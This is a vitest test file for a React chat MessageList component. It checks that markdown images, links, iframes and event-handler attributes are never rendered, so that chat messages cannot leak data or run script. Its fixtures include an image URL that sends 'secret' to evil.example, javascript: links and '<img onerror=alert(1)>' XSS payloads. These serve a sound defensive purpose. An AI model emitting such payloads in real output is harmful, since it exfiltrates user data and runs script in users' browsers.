/**
 * MessageList never renders an image: a markdown image in a message would
 * make the browser call a third-party server (tracking pixel, data leaving
 * through the URL). Audit of 14 December 2026, lot 3.
 */
import { describe, expect, it } from 'vitest';
import { render, screen } from '@testing-library/react';

import { MessageList } from '@/app/components/ai/parts/MessageList';
import { sanitizeModelChunk } from '@/lib/ai/sanitizer';

describe('MessageList — no remote content', () => {
  it('drops markdown images from both roles and keeps the text', () => {
    const { container } = render(
      <MessageList
        isStreaming={false}
        messages={[
          {
            role: 'user',
            content:
              '<user_question>\navant ![pixel](https://evil.example/p.png?d=secret) après\n</user_question>',
          },
          { role: 'assistant', content: 'réponse ![x](https://evil.example/q.png) finale' },
        ]}
      />,
    );
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('evil.example');
    expect(screen.getByText(/réponse/)).toBeInTheDocument();
    expect(screen.getByText(/avant/)).toBeInTheDocument();
  });

  it('renders links as plain underlined text, never as anchors', () => {
    const { container } = render(
      <MessageList
        isStreaming={false}
        messages={[{ role: 'assistant', content: 'voir [ici](https://evil.example/) merci' }]}
      />,
    );
    expect(container.querySelector('a')).toBeNull();
  });

  // sanitizeModelChunk leaves code alone, and a line that only looks like code
  // to it reaches this component untouched: nothing here may load or click.
  it.each([
    'texte ``` [x](javascript:alert(1)) ![y](https://evil.example/y.png) <img src=x onerror=alert(1)>',
    '```\ncode\n``` [x](https://evil.example/) <https://evil.example/> <iframe src="https://evil.example/">',
    '\\`[x](https://evil.example/)\\` ![y](https://evil.example/y.png)',
  ])('renders %j without a link nor an element of its own', (text) => {
    const { container } = render(
      <MessageList isStreaming messages={[{ role: 'assistant', content: sanitizeModelChunk(text) }]} />,
    );
    expect(container.querySelector('a, img, iframe, script, [onerror], [href], [src]')).toBeNull();
  });
});
